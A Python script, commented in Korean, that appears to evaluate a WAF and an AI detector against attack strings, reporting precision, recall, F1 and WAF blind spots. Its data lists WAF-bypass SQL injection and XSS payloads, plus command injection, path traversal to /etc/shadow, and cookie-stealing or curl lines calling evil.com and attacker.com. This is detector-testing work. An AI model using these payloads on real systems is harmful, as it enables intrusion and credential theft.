"""
WAF + AI 탐지 성능 평가 스크립트
────────────────────────────────────────────────────────
1. Bypass 페이로드 실험  → WAF 룰이 잡는지 확인
2. Precision / Recall / F1 측정
3. WAF 사각지대 찾기     → WAF는 통과했지만 AI가 잡은 케이스
"""

import sys, os, time
sys.path.insert(0, os.path.dirname(__file__))

from waf.rules import WAFEngine
from model.detector import AIDetector
from testlog import record_run

_T0 = time.time()
waf = WAFEngine()
ai  = AIDetector()

SEP  = "─" * 60
SEP2 = "═" * 60

def check(payload):
    w = waf.check(payload)
    a = ai.predict(payload)
    return w, a, (w["blocked"] or a["blocked"])

def pct(n, d): return f"{100*n//max(d,1)}%"


# ════════════════════════════════════════════════════════
#  1. BYPASS 페이로드 실험
#     목표: WAF 룰을 우회하는 인코딩/변형 페이로드가
#           AI에 의해 잡히는지 확인
# ════════════════════════════════════════════════════════

BYPASS_CASES = [
    # ── URL 인코딩 우회 ──────────────────────────────────
    ("URL 인코딩",        "%27%20OR%20%271%27%3D%271"),          # ' OR '1'='1
    ("이중 URL 인코딩",    "%2527%2520OR%25201%253D1"),            # %25 = % → 이중 디코딩
    ("유니코드 인코딩",    "\u0027 OR \u00271\u0027=\u00271"),    # 유니코드 따옴표

    # ── 대소문자 혼합 ─────────────────────────────────────
    ("대소문자 혼합 SQLi", "SeLeCt UsErNaMe FrOm UsErS"),
    ("대소문자 혼합 XSS",  "<ScRiPt>AlErT(1)</sCrIpT>"),
    ("대소문자 UNION",     "uNiOn SeLeCt 1,2,3--"),

    # ── 공백 대체 ────────────────────────────────────────
    ("탭으로 공백 대체",   "UNION\tSELECT\tusername\tFROM\tusers"),
    ("주석으로 공백 대체", "UNION/**/SELECT/**/username/**/FROM/**/users"),
    ("개행으로 공백 대체", "UNION\nSELECT\nusername\nFROM\nusers"),

    # ── HTML 인코딩 XSS ──────────────────────────────────
    ("HTML 엔티티 XSS",    "&lt;script&gt;alert(1)&lt;/script&gt;"),
    ("Hex 인코딩 XSS",     "<script>\\x61\\x6c\\x65\\x72\\x74(1)</script>"),
    ("Base64 XSS",         "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>"),

    # ── 중첩/변형 ────────────────────────────────────────
    ("중첩 태그 XSS",      "<scr<script>ipt>alert(1)</scr</script>ipt>"),
    ("NULL 바이트",        "ad\x00min'--"),
    ("SQLi 주석 변형",     "' OR 1=1#"),
    ("MySQL 인라인 주석",  "' /*!OR*/ '1'='1"),

    # ── 정상처럼 보이는 악성 ─────────────────────────────
    ("정상처럼 보이는 SQLi","username=admin&password=1234' AND '1'='1"),
    ("긴 정상+SQLi 혼합",  "안녕하세요 검색어입니다 ' OR 1=1-- 일반텍스트"),
]

print(SEP2)
print("  1. BYPASS 페이로드 실험")
print(SEP2)
print(f"{'케이스':<22} {'WAF':^8} {'AI':^8} {'FINAL':^8}  페이로드")
print(SEP)

waf_bypassed_ai_caught = []

for name, payload in BYPASS_CASES:
    w, a, final = check(payload)
    waf_mark  = "BLOCK ✓" if w["blocked"] else "pass  ·"
    ai_mark   = f"BLOCK({a['confidence']:.2f})" if a["blocked"] else f"pass ({a['confidence']:.2f})"
    final_mark = "🚫 BLOCK" if final else "✅ PASS"

    # WAF는 통과했지만 AI가 잡은 케이스 수집
    if not w["blocked"] and a["blocked"]:
        waf_bypassed_ai_caught.append((name, payload, w, a))

    short = payload[:40] + ("…" if len(payload) > 40 else "")
    print(f"  {name:<20} {waf_mark:<8} {ai_mark:<16} {final_mark}  {short}")


# ════════════════════════════════════════════════════════
#  2. Precision / Recall / F1
#     라벨: 1=악성, 0=정상
#     예측: WAF OR AI 중 하나라도 block → 악성으로 판단
# ════════════════════════════════════════════════════════

# 테스트셋 (학습 데이터와 별개)
TEST_MALICIOUS = [
    "' OR '1'='1",
    "UNION SELECT * FROM users--",
    "<script>document.location='http://evil.com?c='+document.cookie</script>",
    "| whoami",
    "../../etc/shadow",
    "1 AND SLEEP(5)--",
    "'; DROP TABLE sessions--",
    "<img onerror=alert(document.domain) src=x>",
    "$(curl http://attacker.com)",
    "%27%20UNION%20SELECT%20NULL--",                         # URL 인코딩 SQLi
    "SeLeCt PaSsWoRd FrOm AdMiN--",                          # 대소문자
    "UNION/**/SELECT/**/username/**/FROM/**/users",           # 주석 공백
    "1 OR 1=1",
    "<svg/onload=alert(1)>",
    "; cat /etc/passwd",
]

TEST_BENIGN = [
    "hello",
    "홍길동",
    "2025-05-01",
    "search python tutorial",
    "user@example.com",
    "my password is secure",
    "Flask web framework tutorial",
    "SELECT your seat carefully",
    "script writing for film",
    "or maybe tomorrow",
    "union of workers",
    "image upload feature",
    "http://mysite.com/post/1",
    "안녕하세요 게시글 내용입니다",
    "security is important",
]

print(f"\n{SEP2}")
print("  2. Precision / Recall / F1")
print(SEP2)

TP = FP = TN = FN = 0
results = []

for payload in TEST_MALICIOUS:
    w, a, final = check(payload)
    if final: TP += 1
    else:      FN += 1
    results.append((payload, 1, final))

for payload in TEST_BENIGN:
    w, a, final = check(payload)
    if final: FP += 1
    else:      TN += 1
    results.append((payload, 0, final))

precision = TP / max(TP+FP, 1)
recall    = TP / max(TP+FN, 1)
f1        = 2 * precision * recall / max(precision+recall, 0.0001)
accuracy  = (TP+TN) / max(TP+FP+TN+FN, 1)

print(f"\n  혼동 행렬:")
print(f"    TP (악성 → BLOCK)  : {TP:3d}   FN (악성 → PASS, 미탐)  : {FN:3d}")
print(f"    TN (정상 → PASS)   : {TN:3d}   FP (정상 → BLOCK, 과탐) : {FP:3d}")
print()
print(f"  Precision  : {precision:.3f}  ({pct(TP,TP+FP)} of BLOCKs were truly malicious)")
print(f"  Recall     : {recall:.3f}  ({pct(TP,TP+FN)} of malicious payloads caught)")
print(f"  F1 Score   : {f1:.3f}")
print(f"  Accuracy   : {accuracy:.3f}")

if FN > 0:
    print(f"\n  ⚠ 미탐(FN) 목록 - 탐지 못한 악성 페이로드:")
    for payload, label, pred in results:
        if label == 1 and not pred:
            print(f"    → {payload}")

if FP > 0:
    print(f"\n  ⚠ 과탐(FP) 목록 - 정상인데 차단한 페이로드:")
    for payload, label, pred in results:
        if label == 0 and pred:
            print(f"    → {payload}")


# ════════════════════════════════════════════════════════
#  3. WAF 사각지대 분석
#     WAF 룰은 통과했지만 AI가 탐지한 케이스
#     → 이게 AI가 실제로 "추가 방어"를 제공하는 증거
# ════════════════════════════════════════════════════════

print(f"\n{SEP2}")
print("  3. WAF 사각지대 (WAF miss → AI catch)")
print(SEP2)
print("  WAF 룰을 우회했지만 AI feature 기반으로 탐지된 케이스")
print()

# bypass 실험 + 전체 테스트셋에서 WAF pass, AI catch 모두 수집
all_payloads = [(p, "bypass") for _, p in BYPASS_CASES] + [(p, "test_mal") for p in TEST_MALICIOUS]
blindspot_cases = []

for payload, src in all_payloads:
    w, a, final = check(payload)
    if not w["blocked"] and a["blocked"]:
        blindspot_cases.append((payload, src, w, a))

if blindspot_cases:
    print(f"  총 {len(blindspot_cases)}건 발견:\n")
    for payload, src, w, a in blindspot_cases:
        print(f"  [{src}]")
        print(f"    페이로드   : {payload[:60]}")
        print(f"    WAF 결과   : PASS (rule={w['rule']})")
        print(f"    AI  결과   : BLOCK (confidence={a['confidence']:.2f}, label={a['label']})")
        print()
else:
    print("  이 테스트셋에서는 WAF 단독 사각지대 없음")
    print("  (더 정교한 bypass 페이로드로 실험해보세요)")

print(SEP2)
print("  완료. logs/ 디렉토리에 요청 로그가 쌓입니다.")
print(SEP2)


# ════════════════════════════════════════════════════════
#  테스트 기록(ledger)에 이번 실행 남기기
# ════════════════════════════════════════════════════════
_elapsed = time.time() - _T0
_payloads_tested = len(BYPASS_CASES) + len(TEST_MALICIOUS) + len(TEST_BENIGN)
_rec = record_run(
    run_type="evaluate",
    backend="rule+ai",
    category="mixed",
    params={
        "bypass_cases":   len(BYPASS_CASES),
        "test_malicious": len(TEST_MALICIOUS),
        "test_benign":    len(TEST_BENIGN),
    },
    counts={
        "payloads_tested": _payloads_tested,
        "blocked":         TP + FP,
        "blindspot":       len(blindspot_cases),
        "TP": TP, "FP": FP, "TN": TN, "FN": FN,
    },
    metrics={
        "precision": round(precision, 3),
        "recall":    round(recall, 3),
        "f1":        round(f1, 3),
        "accuracy":  round(accuracy, 3),
    },
    duration_sec=_elapsed,
    notes="evaluate.py bypass+metrics+blindspot 평가",
)
print(f"\n  📒 테스트 기록 저장됨: run_id={_rec['run_id']}  (누적 기록은 logs/TEST_LEDGER.md)")
